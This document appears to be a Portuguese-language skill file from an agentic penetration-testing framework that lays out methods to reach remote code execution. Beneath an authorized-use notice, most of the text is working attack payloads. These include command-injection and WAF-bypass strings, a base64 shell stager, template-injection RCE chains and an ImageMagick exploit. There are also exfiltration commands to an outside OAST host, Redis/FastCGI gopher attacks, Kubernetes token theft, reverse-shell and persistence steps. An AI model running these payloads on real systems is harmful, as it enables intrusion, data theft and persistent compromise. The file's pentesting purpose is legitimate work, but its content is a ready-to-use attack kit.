---
name: rce
description: Caminhos ate execucao remota de codigo - injecao de comando, desserializacao, injecao de template e avaliacao dinamica - pelos oraculos mais discretos e portaveis, escalando a shell so quando nao houver jeito
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# RCE

> Uso autorizado apenas. O que esta aqui so vale dentro do escopo e das regras de engajamento carregados em ``anubis.guard``. Alvo fora de escopo, voce para na hora.

## Quando usar
Em qualquer ponto onde o input alcanca uma primitiva de execucao: wrapper de comando do SO, avaliador dinamico, template engine, desserializador, pipeline de midia ou ferramental de build. RCE e uma propriedade da fronteira de execucao, nao de uma tecnologia especifica; o trabalho e achar o sink, estabelecer um oraculo discreto e so escalar ate controle duravel ate onde for realmente necessario.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``). O alvo tem que estar in-scope antes de qualquer disparo.
- Sandbox ativo e proxy de evidencia de pe sempre que houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Primeiro o oraculo, depois o controle. Eu confirmo execucao de forma silenciosa (callback OAST, delay curto condicionado, diff deterministico de saida) antes de tentar qualquer shell. So encadeio ate reverse shell quando leitura seletiva e um unico comando direcionado nao resolvem, e nunca deixo shell persistente quando um comando ja prova o ponto. Reverse shell em alvo real e ruido e risco; so paga quando o objetivo do engajamento exige sessao interativa.

Antes de disparar: identifique a plataforma (Unix vs Windows) e a linguagem do sink. Mandar `;sleep 1` num host Windows nao prova nada e queima o vetor.

### Onde procurar o sink

Execucao de comando por wrappers (shell, utilitarios, CLIs chamadas com argumento montado a partir de input); avaliacao dinamica (template engine, expression language, `eval`/`vm`); desserializacao insegura e cadeias de gadget; pipelines de midia e documento (ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg); SSRF que alcanca servico interno com primitiva de execucao (FastCGI, Redis); e a borda de container quando a RCE na app abre caminho para o node ou o cluster. Os pontos mais comuns na pratica: funcionalidade de "ping"/"nslookup" na UI, conversao de arquivo, geracao de PDF ou thumbnail, webhook configuravel e qualquer feature que roda uma ferramenta de linha de comando por baixo.

### Oraculos

**Tempo.** Unix: `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`, `$(sleep 1)`, sempre condicionado a um subcomando curto para reduzir ruido. Windows: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`, PowerShell `Start-Sleep -s 2`. Rode cada medida mais de uma vez e compare com um request de controle sem o sleep.

**OAST.** Rode `interactsh-client -v` no sandbox para cunhar um dominio `*.oast.fun` unico e substitua `attacker.tld` por ele. Cada hit DNS/HTTP aparece no stdout em tempo real:
```bash
nslookup $(whoami).xyz.oast.fun
curl https://xyz.oast.fun/$(hostname)
```
O OAST tambem exfiltra saida curta embutida no subdominio, o que resolve o caso cego onde a resposta HTTP nao reflete nada.

**Saida direta.** `;id;uname -a;whoami`, ou codificada `;(id;hostname)|base64` para sobreviver a filtros de caractere e a parsing que engasga com quebra de linha.

### Injecao de comando

Delimitadores Unix: `; | || & && `cmd` $(cmd) ${IFS}` mais quebra de linha e tab; Windows: `& | || ^` e, no PowerShell, `;` e `|`. Alem de encadear comando, injete argumentos na CLI (`--output=/tmp/x`, `--config=`, `-o ProxyCommand=` em ssh, `--use-askpass`) e saia de segmentos entre aspas alternando aspas e escape. Force caminho absoluto (`/usr/bin/id`) em vez de confiar no PATH, caia em builtins ou ferramentas alternativas quando `id` for filtrado (`printf`, `getent`, `whoami`), e use `sh -c`/`cmd /c`/`powershell -enc` para chegar no shell.

Para furar filtro: whitespace via `${IFS}`, `$'\t'`, `<`; token splitting (`w'h'o'a'm'i`, `wh\oami`); montagem por variavel (`a=i;b=d; $a$b`); stager base64 (`echo payload | base64 -d | sh`); glob para esconder caminho (`/???/??t /???/p??swd`); e em PowerShell `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))` ou `-EncodedCommand`. Argument injection muitas vezes e mais limpa que command injection: se voce consegue colar uma flag numa CLI conhecida, as vezes nem precisa de metacaractere de shell.

### Injecao de template

Faca o fingerprint da engine (Jinja2, Twig, Blade, Freemarker, Velocity, Thymeleaf, EJS, Handlebars, Pug) antes de escolher a cadeia. Sondas minimas:
```
Jinja2: {{7*7}} -> {{cycler.__init__.__globals__['os'].popen('id').read()}}
Twig: {{7*7}} -> {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: ${7*7} -> <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```
A skill de ssti cobre as cadeias por engine em detalhe, inclusive escape de sandbox e as pegadinhas de leitura de stdout.

### Desserializacao e expression language

- **Java:** cadeias de gadget (CommonsCollections, BeanUtils, Spring, Groovy) montadas com ysoserial; cadeias JNDI/LDAP estilo Log4Shell quando os lookups sao alcancaveis. Procure `readObject`, `ObjectInputStream`, endpoints RMI/JMX e cookies/parametros com blob base64 que comeca em `rO0AB` (magic de Java serializado).
- **.NET:** BinaryFormatter, LosFormatter, DataContractSerializer, Json.NET com `TypeNameHandling`; ViewState sem MAC ou com machineKey vazada (gere o gadget com ysoserial.net).
- **PHP:** `unserialize()` em input e metadata de PHAR disparada por wrapper `phar://` em funcao de filesystem; gadget autoloaded em frameworks e plugins (monte com PHPGGC).
- **Python/Ruby:** pickle, `yaml.load`/`unsafe_load`, `Marshal.load`; auto-desserializacao em filas, caches e cookies de sessao.
- **Expression languages:** OGNL (Struts), SpEL (Spring), MVEL, EL chegando a `Runtime`/`ProcessBuilder`/`exec`.

### Pipelines de midia e documento

ImageMagick/GraphicsMagick (teste os vetores legados mesmo com policy.xml no lugar, porque policy incompleta e comum):
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```
Ghostscript aceita PostScript embutido em PDF/PS com operador de arquivo `%pipe%id` (familia de CVEs `-dSAFER` burlado). ExifTool pode invocar ferramenta externa por metadata forjada (CVE-2021-22204, via DjVu). LaTeX executa via `\write18`/`--shell-escape` e piping de `\input`. ffmpeg abusa de concat e de protocolo (`file:`, `http:`, playlist HLS) conforme as flags de compilacao. Qualquer upload que vira thumbnail ou PDF e candidato: mande o arquivo malicioso e observe o OAST.

### SSRF ate RCE

FastCGI: `gopher://` para o php-fpm montando os records FPM que setam `PHP_VALUE` e invocam `system`/`exec`. Redis: `gopher://` para escrever cron em `/var/spool/cron`, `authorized_keys` no home, ou um webshell no webroot via `CONFIG SET dir`/`dbfilename`, ou carregar modulo quando permitido. Interfaces admin internas que viram RCE na hora: script console do Jenkins (`/script`), Spark UI, kernel do Jupyter, Actuator do Spring (`/jolokia`, `/env` + refresh). A skill de ssrf cobre a construcao dos payloads gopher.

### Container e Kubernetes

Com RCE na app, inspecione `/.dockerenv`, `/proc/1/cgroup`, e enumere mounts e capabilities (`capsh --print`, `cat /proc/self/status | grep Cap`). Abusos classicos: `docker.sock` montado (crie um container com `/` do host montado), `hostPath`, container privilegiado, escrita em `/proc/sys/kernel/core_pattern` ou em `release_agent` de cgroup. No Kubernetes, roube o token em `/var/run/secrets/kubernetes.io/serviceaccount/token`, consulte a API por pods e secrets com ele, fale com o kubelet em 10250/10255 (`/run`, `/exec`) e escale via pod privilegiado, `hostPath` ou daemonset.

### Bypass

Diferencas de encoding (URL, Unicode, comentario, caixa mista), request smuggling para atingir um parser alternativo atras do proxy, binarios alternativos e caminho absoluto (busybox, sh, env, perl, python como shell), variacao Windows (PowerShell vs CMD vs WMIC vs mshta) e bypass de constrained language mode do PowerShell. Quando um WAF bloqueia a palavra do comando, monte por concatenacao de variavel ou por glob e mantenha um request de controle que passa pelo filtro mas falha no sink, para confirmar que voce ainda esta mirando o parser certo.

### Pos-exploracao

Escalada local: `sudo -l`, binarios SUID (`find / -perm -4000 2>/dev/null`), capabilities (`getcap -r / 2>/dev/null`), kernel exploit so em ultimo caso. Persistencia: cron/systemd de usuario, web shell atras de auth, hook de plugin, supply chain em CI/CD. Lateral: chave SSH, credencial do metadata de cloud, token de servico interno, reuso de credencial encontrada em `.env` e historico de shell.

### Ferramental

Listener de reverse shell: `ncat -lvnp 4444` no sandbox (`ncat` e a variante de netcat da imagem). Combine com payload de shell one-shot somente quando OAST e leitura seletiva nao bastarem, e documente a hora exata da conexao.

### Validacao

1. Oraculo minimo e confiavel (DNS/HTTP/tempo) provando execucao, com request de controle ao lado.
2. Contexto do comando capturado (uid, gid, cwd, env) e saida controlada.
3. Persistencia ou file write demonstrado sob as restricoes reais da app.
4. Em container, tentativa de travessia de fronteira (arquivo do host, API kube) e se de fato funciona.
5. PoCs minimas e reproduziveis entre execucoes e transportes.

### Falsos positivos

- So crash ou timeout, sem comportamento controlado por tras.
- Execucao filtrada de um subconjunto fixo de comandos, sem argumento controlado de verdade.
- Interpretador em sandbox numa VM restrita, sem IO nem spawn de processo.
- Saida simulada ou mockada que nao vem de comando realmente executado.

### Impacto

Controle remoto do sistema sob o usuario da app, com possivel escalada a root; roubo de dado, comprometimento de chave de assinatura, insercao em supply chain, movimento lateral; e comprometimento de cluster quando a RCE se soma a config errada de container ou Kubernetes.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (o par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
